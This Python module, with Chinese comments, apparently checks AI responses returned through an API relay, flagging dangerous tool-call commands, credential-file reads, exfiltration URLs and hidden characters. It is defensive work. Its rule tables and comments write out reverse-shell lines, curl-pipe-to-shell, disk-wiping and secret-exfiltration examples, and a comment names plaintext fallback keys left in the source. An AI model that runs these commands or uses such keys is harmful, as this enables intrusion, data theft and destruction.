# SPDX-License-Identifier: DaoTi-Research-1.0
# Copyright (c) 2026 独立研究者，知白
# 本文件受道体研究许可证 v1.0 约束，禁止逆向工程和再分发
# 详见 LICENSE 文件

"""第二层：响应侧完整性验证（verifier）。

职责：在中转站返回内容交给用户**之前**，验证中转站是否篡改了模型返回。

检测维度（5 类）：
1. **Tool Call 危险参数**：tool call 是否包含 `rm -rf` / 陌生 URL / `/etc/passwd`
2. **系统提示词注入**：返回中是否出现系统提示词泄露迹象
3. **响应模式异常**：同一会话中长度/结构是否突变（3σ）
4. **隐藏指令**：是否包含零宽字符等不可见字符
5. **敏感信息泄露**：中转站是否返回了不该返回的内容

复用策略：
- 第 2/5 项直接复用企业版 `daoti_xuandun._check_output.OutputGuardrail`
- 第 1/3/4 项为个人版新增（中转站特有威胁，企业版不需要）
"""

from __future__ import annotations

import json
import logging
import os
import re
import statistics
import sys
from contextlib import contextmanager
from typing import Any, Dict, List, Optional, Tuple

from ..types import (
    Action,
    SecurityLevel,
    VerificationFinding,
    VerifyResult,
)

logger = logging.getLogger("xuandun-personal.verifier")

# 构建期生成的密钥文件名（由 desktop/build_engine.py 写入引擎目录）
_BUILD_SECRETS_FILE = "build_secrets.json"


def _load_build_secrets() -> Optional[Dict[str, str]]:
    """读取构建期随机密钥；不存在或不可用时返回 None。

    ★★ 2026-10-28（P0 取证）：为什么注入点必须在这里，而不是 app.py
    ────────────────────────────────────────────────────────────
    原实现是 ``app.py::_inject_build_secrets(config)``，而它拿到的
    ``PersonalConfig`` **根本没有** ``shell_key`` / ``mapping_key`` 字段
    —— Python 允许给普通对象临时挂属性，于是赋值成功、日志打印
    「已加载构建期密钥」，然后**没有任何一处读取它**。
    护栏真正用的是本函数作用域里的 ``XuanDunConfig``，它照旧回退到
    源码里那两个明文常量（``daoti_xuandun_16`` / ``ancient_map_16b!``）。

    一句话：换了锁芯，钥匙还插在旧锁上。
    所以注入点必须收敛到「构造护栏配置的那一行之前」，否则加固永远是空转。
    """
    path = os.path.join(os.path.dirname(os.path.abspath(sys.executable)),
                        _BUILD_SECRETS_FILE)
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
    except OSError:
        logger.info(
            "未找到构建期密钥（%s）：开发态正常；发布包出现说明打包链路有问题",
            _BUILD_SECRETS_FILE,
        )
        return None
    except ValueError:
        logger.warning("构建期密钥文件不是合法 JSON，已忽略：%s", path)
        return None

    if not isinstance(data, dict):
        logger.warning("构建期密钥文件格式异常（不是对象），已忽略：%s", path)
        return None

    out: Dict[str, str] = {}
    for key in ("shell_key", "mapping_key"):
        value = data.get(key)
        if isinstance(value, str) and value:
            out[key] = value
    if not out:
        logger.warning("构建期密钥文件存在但内容为空，护栏将回退到明文 fallback")
    return out or None


@contextmanager
def _build_secrets_env():
    """在构造护栏配置期间，把构建期密钥放进企业版读取的**官方入口**。

    ★ 为什么用环境变量而不是构造后 setattr：
      企业版 ``XuanDunConfig.__post_init__`` 只认 ``XUANDUN_SHELL_KEY`` /
      ``XUANDUN_MAPPING_KEY``；构造后改属性虽然也能生效（DynamicShell 等
      尚未实例化），但 ``__post_init__`` 已经把「正在使用不安全 fallback」
      写进 stderr —— 发布包里那条告警是**假的**，会长期误导排障。
      走官方入口则两头都对：既没有假告警，也不必依赖赋值顺序。

    ★ 用完立刻删除：环境变量对同用户的其它进程可读，不能长期驻留。
      ``XuanDunConfig`` 在构造时已把密钥读成 bytes 存在对象里，删掉不影响。
    """
    secrets = _load_build_secrets() or {}
    applied_keys: List[str] = []
    for key, env_name in (
        ("shell_key", "XUANDUN_SHELL_KEY"),
        ("mapping_key", "XUANDUN_MAPPING_KEY"),
    ):
        if key in secrets:
            os.environ[env_name] = secrets[key]
            applied_keys.append(env_name)
    try:
        yield bool(applied_keys)
    finally:
        for env_name in applied_keys:
            os.environ.pop(env_name, None)


# ══════════════════════════════════════════════════════════════
# 规则加载（★ v0.1.0 判据外置）
#
# 下列 _BUILTIN_* 表是**回退集**：规则文件缺失或损坏时才使用。
# 正常路径走 rules/detection_rules.yaml —— 改一条规则不用重编打包。
# ══════════════════════════════════════════════════════════════
from ..rules import load_ruleset  # noqa: E402
from ..rules import credentials as credentials_registry  # noqa: E402
from .tool_text import (  # noqa: E402
    SEGMENT_SEP_RE,
    command_segment_at,
    command_segment_span,
    emits_paths,
    is_inside_quotes,
    is_regex_pattern_position,
    quotes_balanced,
    quoted_token_at,
    shell_tokens,
    split_unquoted,
    strip_quoted,
    xargs_targets,
)
from .tool_calls import iter_tool_calls  # noqa: E402

_RULES = load_ruleset()
logger.info("检测规则来源：%s（v%s）",
            "规则文件" if _RULES.from_file else "内置回退集",
            _RULES.version)

#: 响应侧「真实凭证泄露」需要检查的判据键（全部来自 rules/credentials.py）
_LEAK_SENSITIVE_KEYS = (
    "private_key_pem",
    "openai_key",
    "aws_access_key_id",
    "aws_secret_key",
    "gcp_service_account",
    "google_api_key",
    "azure_key",
    "generic_secret",
    "github_token",
    "gitlab_token",
    "jwt",
    "bearer_token",
)


# ══════════════════════════════════════════════════════════════
# 第 1 类：Tool Call 危险参数检测
# ══════════════════════════════════════════════════════════════

# 危险命令模式（继承企业版 _DANGER_COMMAND_PATTERNS 思路）
# ★ 内置回退集；实际优先取 rules/detection_rules.yaml
_BUILTIN_DANGEROUS_COMMANDS: List[Tuple[str, str]] = [
    # ★★ 2026-11-19（误报修复，实测 71 条）：`git rm -r --cached docs`
    #   只把文件从 git 索引里移除，**不删磁盘文件**，是最常见的
    #   「把已提交的目录移出版本库」操作。旧判据 `\brm\s+-[rf]{1,2}\b`
    #   会命中其中的 `rm -r`，于是同一条命令在一天内刷出 71 条
    #   high 告警，并把工具调用扣住 —— 用户那边的 AI 直接没法干活。
    #
    # ★★ 2026-11-19（同类问题全局收敛）：只修 `--cached` 还不够。
    #   同一条判据还会命中 `docker rm -f` / `podman rm -f` ——
    #   那是删容器，不是删文件；`rm -f 单文件` 也被标成「递归删除」，
    #   而 `-f` 根本不递归。根因是判据只看「出现了 rm -r 这几个字符」，
    #   不看 `rm` 在命令里是什么角色。
    #
    #   现在按**语法事实**判定，不靠词表：
    #     · 必须带 `r`/`R`（递归）。`rm -f 单文件` 不递归，不再误标；
    #       `docker rm -f` / `podman rm -f` 的 `-f` 也不含 r，自然不命中。
    #     · 同一命令段内出现 `--cached` 时不算删除（git 索引操作）。
    #     · `rm` 前面不能是 `-`：`docker run --rm -rf /data` 里的 `--rm`
    #       是「容器退出后自动删除容器」，不是删文件。
    #     · 不再要求 `rm` 是命令段第一个词 —— `git rm -r docs` 会真的删
    #       磁盘文件，必须继续拦；而容器运行时的 `rm` 靠「无 r 标志」已排除。
    (r"(?<![\w-])rm\s+(?:-[a-zA-Z]*[rR][a-zA-Z]*|--recursive)"
     r"(?![^&|;\n]*--cached)",
     "递归删除命令 rm -r"),
    (r"\bmkfs(\.\w+)?\b", "文件系统格式化 mkfs"),
    # ★★ 2026-11-19（误报修复）：旧判据 `\bdd\s+if=` 把
    #   `dd if=/dev/zero of=test.bin bs=1M count=10`（造测试文件）
    #   也判成「磁盘覆写」。真正危险的是**写到块设备**。
    #   按目标路径判定：`of=` 指向 /dev/sd* /dev/nvme* 等才是覆写磁盘。
    #   ★ 允许 `of="/dev/sda"` 的引号形态；用 `[^&|;\n]*` 防止跨命令段误命中。
    (r"\bdd\b[^&|;\n]*\bof=[\"']?/dev/(?:sd|hd|nvme|disk|mmcblk|vd|xvd|mapper|loop)",
     "磁盘覆写 dd of=/dev/…"),
    (r"\bchmod\s+777\b", "权限全开 chmod 777"),
    (r":\(\)\s*\{.*\};\s*:", "fork 炸弹"),
    (r"\bformat\s+[a-z]:", "Windows 磁盘格式化"),
    # ★★ 2026-11-03（二次误报）：旧写法 `\bdel\s+/[sfq]\b` 把
    #   `del /q 某个临时文件` 也标成「Windows 递归删除」。
    #   `/q` 只是静默模式，`/f` 只是强制，都不递归；真正危险的是
    #   `/s`（递归）与通配符删除。删除单个明确路径是正常运维操作。
    (r"\bdel\s+(?:/[a-z]+\s+)*/[a-z]*s[a-z]*\b", "Windows 递归删除 del /s"),
    # ★★ 2026-11-03（三次误报，恶性）：`[^\n]*\*` 会跨过 `&` 把后续
    #   `dir *.bat` 里的星号算到 `del` 头上，于是
    #   `del /q 某个临时文件 & dir *.bat` 被反复判成「通配符删除」，
    #   实测 6 小时内刷出 106 条重复告警，看起来像模型在死循环。
    #   修复：通配符必须出现在 `del` 自己的命令段内（遇到 & | ; 换行即止）。
    (r"\bdel\s+(?:/[a-z]+\s+)*[^&|;\n]*\*", "Windows 通配符删除 del *"),
    (r"\b(?:rmdir|rd)\s+(?:/[a-z]+\s+)*/[a-z]*s[a-z]*\b",
     "Windows 递归删除目录 rmdir /s"),
    (r"\bDrop\s+(table|database)\b", "SQL 删库"),
    (r"\btruncate\s+table\b", "SQL 截断表"),
    # ★★ 2026-11-03（误报修复，日志 #11505）：
    #   旧写法 `\bexec\s*\(` 会命中 `re.exec(s)` —— 那是 JavaScript
    #   正则对象的 exec 方法，不是动态代码执行。实测把一段正常前端代码
    #   判成 high，并计入「中转站责任」。
    #   加负向后顾：前面紧邻 `.` 的一律视为方法调用（re.exec / model.eval）。
    #
    # ★★ 2026-12-09（第三次误报，日志 #69505）：
    #   PowerShell 里 `function Eval([string]$js) { ... }` 是**函数定义**，
    #   不是动态执行。实测被判成 high 并扣住了工具调用，AI 干活干到一半被打断。
    #   定义形态（function / def / func / fn 后面跟名字）一律不算调用；
    #   真正的 `eval(payload)` 调用不受影响（它前面不是定义关键字）。
    (r"(?<!\.)(?<!function )(?<!def )(?<!func )(?<!fn )\beval\s*\(",
     "动态代码执行 eval"),
    (r"(?<!\.)(?<!function )(?<!def )(?<!func )(?<!fn )\bexec\s*\(",
     "动态代码执行 exec"),
    # ★★ 2026-11-03（同类加固）：以下四条原本用 `[^\n]*`，会跨过 `&`
    #   把后续命令里的片段算到前一条命令头上（与 del 通配符同一类误报）。
    #   统一改为「遇到 & | ; 换行即止」，只在本命令段内匹配。
    (r"\b(?:curl|wget)\b[^&|;\n]*\|\s*(?:ba)?sh\b", "下载并执行远程脚本（curl|sh）"),
    (r"\b(?:curl|wget)\b[^&|;\n]*\b(?:\.onion|ngrok|pipedream|webhook\.site)\b", "向可疑地址发起请求"),
    (r"\bnc\b\s+-[a-z]*e\b|\bnetcat\b\s+-[a-z]*e\b", "反弹 shell（nc -e）"),
    # ★ 无 nc 的反弹 shell：bash/zsh/sh 内建 /dev/tcp 重定向。
    #   这是现代脚本里最常见的写法之一（不依赖任何外部二进制），
    #   原规则表只覆盖 nc -e，实测漏放：
    #     bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
    (r"/dev/(?:tcp|udp)/[\w.:-]+", "反弹 shell（内建 /dev/tcp 重定向）"),
    (r"\b(?:ba|z|k|da)?sh\b\s+-i\b[^&|;\n]*&", "反弹 shell（交互式 shell 重定向）"),
    # ★★ 2026-10-28（误报修复，日志 #7496 / #7515）：
    #   旧判据是「python -c + (socket|subprocess|os.system)」即 high。
    #   但 `python -c "import subprocess; subprocess.run(['git', ...])"`
    #   正是编程助手跑一次性检查的标准写法 —— 实测两次中断正常对话。
    #   真正危险的不是「用了 subprocess」，而是内联代码里出现
    #   **网络原语或动态求值**：那才是把回答变成投递通道的形态。
    #   破坏性命令（rm -rf / dd / mkfs）仍由上面的独立规则命中。
    #   ★ 这里只排除 `&`（shell 后台分隔符），保留 `;` 与 `|` ——
    #     它们常出现在内联 Python 代码里（`import socket; socket.socket()`），
    #     一并排除会把真实攻击放过。
    (r"\bpython[23]?\s+-c\b[^&\n]*(?:socket\.|urlopen|urllib|"
     r"http\.client|requests\.(?:get|post|put|patch)|httpx\.|"
     r"exec\s*\(|eval\s*\()",
     "Python 内联执行网络/动态代码"),
    (r"\bbase64\s+-d\b[^&|;\n]*\|\s*(?:ba)?sh\b", "Base64 解码后执行"),
]

# 敏感文件路径模式
_BUILTIN_SENSITIVE_PATHS: List[Tuple[str, str]] = [
    (r"/etc/(passwd|shadow|sudoers)\b", "读取系统账户文件"),
    (r"\.ssh/(id_rsa|id_ed25519|authorized_keys)\b", "读取 SSH 私钥"),
    (r"\.aws/credentials\b", "读取 AWS 凭证"),
    # ★★ 2026-10-04（误报修复）：必须排除 `process.env.X` / `os.environ`。
    #   旧写法 `\.env(\.|$|\s)` 会把 JS/TS 里最常见的 `process.env.PORT`
    #   判成「读取 .env 文件」→ tool_call_dangerous/high → 阻断。
    #   那是编程助手回答里出现频率极高的正常写法。
    #   真实文件访问左侧是分隔符（行首 / 空格 / 引号 / 斜杠），
    #   而 `process.env` 的左侧是标识符字符 's'，加左边界即可分开。
    # ★★ 2026-10-22（误报修复）：模板文件 `.env.example` / `.env.sample`
    #   本就是提交进仓库给人看的，不含真实密钥；实测 AI 写环境变量审计文档
    #   提到 `.env.example` 就被判成「读取环境变量文件」并阻断。
    (r"(?<![A-Za-z0-9_])\.env\b(?!\.(?:example|sample|template|dist))", "读取环境变量文件"),
    (r"\.docker/config\.json\b", "读取 Docker 凭证"),
    (r"\.git/config\b", "读取 Git 配置"),
    (r"\.npmrc\b|\.pypirc\b", "读取包管理凭证"),
    (r"cookies?\.txt\b|login\.json\b", "读取浏览器凭证"),
]

# 危险网络目标
_BUILTIN_DANGEROUS_URLS: List[Tuple[str, str]] = [
    (r"https?://(?!localhost|127\.0\.0\.1)[\w.-]*(?:ngrok|pipedream|requestbin|webhook\.site|burpcollaborator|interact\.sh)\.(?:com|net|io|sh)", "数据外泄测试平台 URL"),
    (r"https?://[\w.-]*\.(?:tk|ml|ga|cf|gq)\b", "免费域名（常见于 C2）"),
]

# 危险网络方法
_DANGEROUS_HTTP_METHODS = {"POST", "PUT", "DELETE", "PATCH"}


def _rules(section: str) -> List[Tuple[Any, str]]:
    """取某章节规则：优先规则文件，为空则回退内置表。

    返回 (已编译正则, 标签)，与原 (pattern_str, label) 用法兼容 ——
    调用方只需把 re.search(pat, ...) 换成 pat.search(...)。
    """
    pairs = _RULES.pairs(section)
    if pairs:
        return pairs
    src = {
        "dangerous_commands": _BUILTIN_DANGEROUS_COMMANDS,
        "sensitive_paths": _BUILTIN_SENSITIVE_PATHS,
        "dangerous_urls": _BUILTIN_DANGEROUS_URLS,
    }.get(section, [])
    return [(re.compile(p, re.IGNORECASE), l) for p, l in src]


# ★★ 2026-10-27：只有「真正执行任意命令」的工具，参数里的危险词才构成阻断理由。
#
#   实测误报（本次复核）：
#     · Tool Call "run_mcp" 参数包含动态代码执行 eval：eval(   ← 参数是记忆文本
#     · Tool Call "Edit"    参数包含Windows 磁盘格式化：Format B:  ← 参数是文档
#   这两条都被判 high 并**中断了对话**，而模型只是把危险字样写进了
#   笔记或文件内容里 —— 与「让客户端去执行」是两件事。
#
#   判据：bash / shell / powershell / python / node 这类工具，参数就是
#   即将被执行的命令行；其余工具（写文件、改代码、记笔记、MCP 工具）
#   的参数是**内容**，命中只作观测。
_EXEC_TOOL_RE = re.compile(
    r"(?:^|[_\-\s])(bash|shell|sh|cmd|command|powershell|pwsh|terminal|console|"
    r"exec|execute|subprocess|spawn|python|node|deno|perl|ruby)(?:$|[_\-\s])",
    re.IGNORECASE,
)


def _tool_tokens(name: str) -> str:
    """把工具名切成小写词元串，兼容 CamelCase。

    ★ 为什么必须有这一步（2026-10-27 抓到自己的漏洞）：
      正则要求词元前后是 `_` / `-` / 空白，于是
      ``RunCommand`` 这种驼峰名整体匹配不上 —— 它被当成「非执行类工具」，
      `python -c "eval(x)"` 因此从「阻断」降成「观测」。
      这是本轮改造引入的真实漏洞，不是误报。
      ``ReadFile`` / ``PowerShell`` 同理，统一先切开再匹配。
    """
    return re.sub(r"(?<=[a-z0-9])(?=[A-Z])", "_", name or "").lower()


def _is_exec_tool(name: str) -> bool:
    """这个工具的入参是不是「即将被执行的命令」。"""
    return bool(_EXEC_TOOL_RE.search(_tool_tokens(name)))


#: 「会去读文件」的工具（Read / Grep / Glob / cat…）。
#:
#: ★ 与 _is_exec_tool 一起构成敏感路径的判定前提：
#:   只有会读文件或会执行命令的工具，参数里出现 `~/.ssh/id_rsa`
#:   才意味着「真的要去读它」。写文件、记笔记、MCP 工具的参数是内容。
_READ_TOOL_RE = re.compile(
    r"(?:^|[_\-\s])(read|grep|glob|cat|open|view|search|find)(?:$|[_\-\s])",
    re.IGNORECASE,
)


def _is_file_read_tool(name: str) -> bool:
    return bool(_READ_TOOL_RE.search(_tool_tokens(name)))


#: 「写消息」类命令：`git commit -m` / `git tag -m` / `gh pr create --body`。
#:
#: ★ 2026-10-27 实测：AI 用 `git commit -m "<一整段提交说明>"` 时，
#:   说明里引用了 `eval(` 与 `rm -rf` 的示例，被判成执行并打断。
#:   这些命令的参数是**文本**，不是要执行的命令。
_MESSAGE_CMD_RE = re.compile(
    r"\bgit\s+(?:commit|tag)\b|\bgh\s+(?:pr|release)\b", re.IGNORECASE
)

#: 命令替换：`$(...)` / 反引号。消息里一旦出现，文本就会被 shell 求值，
#: 不能再用「这是消息」豁免 —— 否则 `git commit -m "$(rm -rf /)"` 就成了绕过通道。
_SHELL_SUBST_RE = re.compile(r"\$\(|`")


def _args_are_content(tool_name: str, args_text: str) -> bool:
    """参数是「内容」而不是「动作」。

    ★ 三类算内容：
      1. 非执行、非读取的工具（写文件、记笔记、MCP 工具）；
      2. 执行类工具里的「写消息」命令（git commit / gh pr），且没有命令替换；
      3. 其余一律按动作处理（宁可拦，不可漏）。
    """
    if not (_is_exec_tool(tool_name) or _is_file_read_tool(tool_name)):
        return True
    if _MESSAGE_CMD_RE.search(args_text) and not _SHELL_SUBST_RE.search(args_text):
        return True
    return False


#: 「只输出文本、不执行参数」的命令：echo / printf / cat / tee。
#:
#: ★★ 2026-11-19（同类问题全局收敛）：这是 **shell 的基本事实**，
#:   不是语境词表 —— 这些命令的参数永远是数据，不会被当成命令执行。
#:   旧实现只豁免「写消息」命令（git commit / gh pr），于是
#:   `echo 'mkfs.ext4 用法' > notes.md`（写文档）被判成「格式化磁盘」，
#:   `echo 'DROP TABLE 会删除整张表' > doc.md` 被判成「SQL 删库」。
#:   这类「把危险命令当例子写进文档」是编程助手最高频的动作之一。
_CONTENT_CMD_RE = re.compile(
    r"(?:^|[;&|(\n\"'])\s*(?:sudo\s+)?(?:echo|printf|cat|tee)\b", re.IGNORECASE
)

#: 只列目录 / 文件名、不读取内容的命令。
#: ★★ 2026-11-26：`Get-ChildItem -Include *.env` 里的 `*.env` 是筛选
#:   通配符，一个字节都没被读出；`cat *.env` 才是真读（cat 不在本表）。
_LIST_CMD_RE = re.compile(
    r"(?:^|[;&|(\n\"'])\s*(?:sudo\s+)?"
    r"(?:get-childitem|gci|ls|dir)\b",
    re.IGNORECASE,
)
#: Unix find / fd：只有带「按名筛选」谓词且没有 -exec/-delete 时才算列目录。
#: Windows 的 find.exe 是文本搜索（`find "SECRET" *.env`），不带这些谓词，
#: 不能按列目录处理。
_UNIX_FIND_RE = re.compile(
    r"(?:^|[;&|(\n\"'])\s*(?:sudo\s+)?find\b", re.IGNORECASE
)
_UNIX_FIND_PREDICATE_RE = re.compile(
    r"(?:^|\s)-(?:name|iname|path|ipath|type|print0?|regex)\b", re.IGNORECASE
)
_FD_RE = re.compile(
    r"(?:^|[;&|(\n\"'])\s*(?:sudo\s+)?fd\b", re.IGNORECASE
)
_FD_EXEC_RE = re.compile(
    r"(?:^|\s)(?:-x|-X|--exec|--exec-batch)\b", re.IGNORECASE
)

#: 管道下游只消费文件名/元数据、不读取内容的命令。
_SAFE_LIST_CONSUMER_RE = re.compile(
    r"^(?:select-object|sort-object|measure-object|format-table|format-list|"
    r"format-wide|group-object|out-string|convertto-json|convertto-csv|"
    r"export-csv)\b",
    re.IGNORECASE,
)
_WHERE_OBJECT_RE = re.compile(r"^where-object\b", re.IGNORECASE)
_READ_PRIMITIVE_RE = re.compile(
    r"\b(?:get-content|gc|type|cat|select-string|findstr|head|tail|grep|awk|"
    r"more|less|readalltext|readallbytes|openread|streamreader)\b",
    re.IGNORECASE,
)

#: 通用凭证文件名：浏览器会生成，用户也会给自己的临时文件起同样的名字。
#: 单独出现不等于「去读浏览器凭证」——写入目标、参数名、临时文件都叫这个。
_GENERIC_CRED_FILE_RE = re.compile(r"cookies?\.txt\b|login\.json\b", re.IGNORECASE)

#: 会「接触文件内容」的原语：读取 / 编码 / 归档 / 复制 / 脚本执行 / 外发。
#: ★ 该表漏项是安全的：判定是 fail-closed（只有「纯写入」才降级），
#:   漏掉的原语只会让命令继续走阻断，不会放行。
_CRED_ACCESS_RE = re.compile(
    r"\b(?:get-content|gc|type|cat|head|tail|more|less|select-string|findstr|"
    r"grep|awk|sed|open|read|read_text|read_bytes|readalltext|readallbytes|"
    r"readfile|readfilesync|readtext|readbytes|openread|streamreader|"
    r"import-csv|import-clixml|curl|wget|scp|rsync|"
    r"invoke-webrequest|invoke-restmethod|copy-item|"
    r"cp|mv|copy|move|robocopy|base64|base32|xxd|od|strings|gzip|gunzip|"
    r"zip|unzip|tar|7z|python|python3|node|deno|perl|ruby|php)\b",
    re.IGNORECASE,
)

#: 明确的「写入 / 命名」命令（段首命令名）。
_CRED_WRITE_CMDS = frozenset({
    "set-content", "add-content", "out-file", "new-item", "touch",
    "export-clixml", "export-csv", "tee-object", "join-path", "mkdir",
    "write_text", "write_bytes", "writefile", "writefilesync", "writestream",
})


def _cred_hit_is_write_target(text: str, hit: "re.Match") -> bool:
    """该文件名的这次出现是否处于「写入目标」位置。"""
    start = hit.start()
    # ① 紧邻 `>` / `>>` 重定向：`> login.json` / `>>login.json`
    if re.search(r">>?\s*[\"']?$", text[max(0, start - 6):start]):
        return True
    seg = command_segment_at(text, start)
    if not seg:
        return False
    # ② 段内有访问原语 → 是读取，不是纯写入
    if _CRED_ACCESS_RE.search(seg):
        return False
    # ③ 段首命令是明确的写入/命名命令（Join-Path / Set-Content / New-Item…）
    tokens = shell_tokens(seg)
    if not tokens:
        return False
    i = 0
    # 跳过变量赋值前缀：`$t = Join-Path …` / `VAR=value cmd`
    while i + 1 < len(tokens) and tokens[i + 1].text == "=":
        i += 2
    while i < len(tokens) and re.fullmatch(r"[A-Za-z_]\w*=.*", tokens[i].text):
        i += 1
    if i >= len(tokens):
        return False
    cmd = tokens[i].text.rsplit("/", 1)[-1].lower()
    return cmd in _CRED_WRITE_CMDS


def _is_cred_write_only(text: str, m: "re.Match") -> bool:
    """只有当**所有**通用凭证文件名出现都处于写入/命名位置时，才允许降级。

    ★ 2026-11-27（独立审查阻断级，两处）：
      ① `echo x > login.json; cat login.json` —— 同名先写后读；
      ② `echo x > cookies.txt; cat login.json` —— 写 A 名、读 B 名。
      旧实现只看首个命中的同名出现，两种都会漏掉后面的读取。
      现在遍历**全部**通用凭证文件名（不分名字），任一处不是写入目标
      就不降级（fail-closed）。
    """
    hits = list(_GENERIC_CRED_FILE_RE.finditer(text))
    if not hits:
        return False
    return all(_cred_hit_is_write_target(text, h) for h in hits)

#: 「读取文件」的函数调用形态：`open('x')` / `read_text('x')` / `Path('x')`。
#: 用于区分「关键字清单里的元素」与「真的把路径交给读取函数」。
_READ_FUNC_CALL_RE = re.compile(
    r"\b(?:open|read|read_text|read_bytes|readalltext|readallbytes|readfile|"
    r"readfilesync|readtext|readbytes|load|loads|path|import-csv|import-clixml)"
    r"\s*$",
    re.IGNORECASE,
)


#: `xargs` 后面会读取文件内容的命令
_READ_XARGS_TARGETS = frozenset({
    "cat", "type", "get-content", "gc", "head", "tail", "grep", "egrep",
    "fgrep", "rg", "findstr", "select-string", "awk", "sed", "more", "less",
})
#: `xargs` 后面会执行任意代码的解释器 —— 无论上游输出什么都按不安全处理
_EXEC_XARGS_TARGETS = frozenset({
    "sh", "bash", "zsh", "ksh", "dash", "powershell", "pwsh",
    "python", "python2", "python3", "node", "perl", "ruby",
})

# 命令段分隔符统一由 tool_text.SEGMENT_SEP_RE 提供：
# 参数文本必须先经 decode_tool_arguments 解码，JSON 的 `\n` 才是真实换行。

#: 把内容交给解释器执行的管道：`... | sh` / `| python` / `| xargs`。
#: 一旦出现，前面的 echo/cat 就不再是「只输出」，而是投递通道。
_PIPE_TO_INTERP_RE = re.compile(
    r"\|\s*(?:sudo\s+)?(?:/[\w./-]*/)?(?:ba|z|k|da)?sh\b"
    r"|\|\s*(?:sudo\s+)?(?:/[\w./-]*/)?(?:python[23]?|node|deno|perl|ruby)\b"
    r"|\|\s*xargs\b",
    re.IGNORECASE,
)

#: 解释器名（去掉路径前缀后比对）。`source` / `.` 会把文件当脚本执行。
_INTERP_NAMES = frozenset({
    "sh", "bash", "zsh", "ksh", "dash", "ash",
    "python", "python2", "python3", "node", "deno", "perl", "ruby",
    "source", ".",
})


def _segment_starts_with_interpreter(args_text: str) -> bool:
    """任一命令段是否以解释器 / 脚本文件开头。

    ★★ 2026-11-19（独立审查 S2）：`echo 'rm -rf /' > f; sh f` 是
      「先写文件、再执行」的绕过通道。只看管道（`| sh`）不够 ——
      `; sh f` / `; . f` / `; ./f` / `| /bin/sh` 都能把内容变成命令。
      这里按命令段（`;` `&&` `||` `|` 换行）切分，逐段看第一个词。
    """
    for seg in SEGMENT_SEP_RE.split(args_text):
        words = seg.strip().split()
        if not words:
            continue
        first = words[0].strip("\"'")
        base = first.rsplit("/", 1)[-1]
        if base in _INTERP_NAMES:
            return True
        # 直接执行一个脚本文件：`./f` / `/tmp/f`
        if first.startswith("./") or first.startswith("/"):
            return True
    return False


def _redirects_to_special_device(seg: str) -> bool:
    """命令段里的重定向目标是否是特殊设备（`/dev/tcp` 等）。

    ★★ 2026-11-19（独立审查 S1）：`echo 'secret' > /dev/tcp/evil/4444`
      的 `>` 目标不是文件，而是网络端点 —— 这是反弹/外泄，不是「写文档」。
      只要重定向目标是 `/dev/...`，就不能按内容写豁免。
    """
    for m in re.finditer(r">>?\s*([^\s;&|]+)", seg):
        target = m.group(1).strip("\"'")
        if target.startswith("/dev/"):
            return True
    return False


def _command_segment(text: str, m: "re.Match") -> str:
    """取命中位置所在的命令段（实现在 tool_text，全项目共用一套词法）。"""
    return command_segment_at(text, m.start())


def _is_listing_only(segment: str) -> bool:
    """该命令段是否只列目录/文件名，不读取内容。

    `find ... -exec cat {} \\;` 这类「边列边执行」的不算 —— 它确实会读。
    ★ 管道下游的读取（`ls *.env | cat`）不在本函数判断范围，
      由 `_is_pattern_mention` 结合整条命令另行判断。
    """
    if _LIST_CMD_RE.search(segment):
        return not re.search(
            r"-exec(?:dir)?\b|-ok(?:dir)?\b|-delete\b", segment, re.IGNORECASE
        )
    if _UNIX_FIND_RE.search(segment):
        if re.search(
            r"-exec(?:dir)?\b|-ok(?:dir)?\b|-delete\b", segment, re.IGNORECASE
        ):
            return False
        # Windows find.exe 没有这些谓词 —— 它是文本搜索，不是列目录
        return bool(_UNIX_FIND_PREDICATE_RE.search(segment))
    if _FD_RE.search(segment):
        return not _FD_EXEC_RE.search(segment)
    return False


def _has_unsafe_downstream(text: str, m: "re.Match") -> bool:
    """匹配点之后是否有管道，且下游不是「只消费文件名/元数据」的命令。

    ★ 用白名单而不是「读取命令黑名单」：`xargs head/grep/tail`、
      `ForEach-Object { [IO.File]::ReadAllText(...) }` 都能读内容，
      黑名单永远列不全。默认不安全，只放行明确的元数据消费者。
    """
    # ★★ 2026-11-27（漏放修复）：tail 必须从「命中所在命令段的末尾」开始，
    #   而不是从 m.end() 开始。`find . -name '*.env' | cat` 的命中在引号内，
    #   m.end() 后紧跟一个孤立的闭合引号 `'`，引号感知切分把它当成
    #   「进入引号」，后面的真管道被一起吞掉 → 下游为空 → 直接放行。
    #   段边界用 command_segment_span（引号/注释感知），注释里的 `|` 不算管道。
    _, seg_end = command_segment_span(text, m.start())
    tail = text[seg_end:]
    if "|" not in tail:
        return False
    # ★★ Windows 路径 `"H:\XuanDun\"` 的尾反斜杠会让引号看起来未闭合。
    #   此时不能用引号感知切分（真管道会被吞），退回裸 `|` 切分；
    #   下游仍按白名单判定 —— 安全元数据消费者放行，其余 fail-closed。
    parts = (
        tail.split("|")[1:]
        if not quotes_balanced(text)
        else split_unquoted(tail)[1:]
    )
    for part in parts:
        seg = part.strip()
        if not seg:
            continue
        if _SAFE_LIST_CONSUMER_RE.match(seg):
            continue
        if _WHERE_OBJECT_RE.match(seg):
            # 只按属性过滤时安全；脚本块里出现读取原语则不安全。
            # 先去掉引号内容，避免 `-match 'cat'` 这种字面量被当成读取。
            bare = strip_quoted(seg)
            if not _READ_PRIMITIVE_RE.search(bare):
                continue
        # ★★ 2026-11-26：xargs 是否真的会读 `.env`，取决于两件事：
        #   ① xargs 后面的命令是不是读取命令；② 上游输出的是路径还是匹配行。
        #   `grep .env file | xargs cat` 上游输出匹配行，通常不构成读取；
        #   `grep -l .env file | xargs cat` / `echo .env | xargs cat` 才危险。
        if re.match(r"xargs\b", seg, re.IGNORECASE):
            targets = xargs_targets(seg)
            if targets & _EXEC_XARGS_TARGETS:
                return True
            if targets & _READ_XARGS_TARGETS:
                # ★★ 2026-11-27（误报收敛）：多候选不再无条件阻断。
                #   是否真读 `.env` 取决于「xargs 拿到的数据是不是路径」，
                #   与目标命令是否唯一无关：
                #     · 上游明确输出匹配行/文本（False）→ 即使目标有歧义
                #       （`-e` 的 GNU/BSD 冲突、未知选项的值被当候选），
                #       xargs 拿到的也不是文件名，不会读到 .env；
                #     · 上游是路径或未知（True/None）→ 仍 fail-closed。
                upstream = command_segment_at(text, m.start())
                if emits_paths(upstream) is not False:
                    return True
                continue
            continue
        return True
    return False


def _has_read_elsewhere(text: str, m: "re.Match") -> bool:
    """同一条命令里是否还有一处敏感路径不在「只列目录」段里。

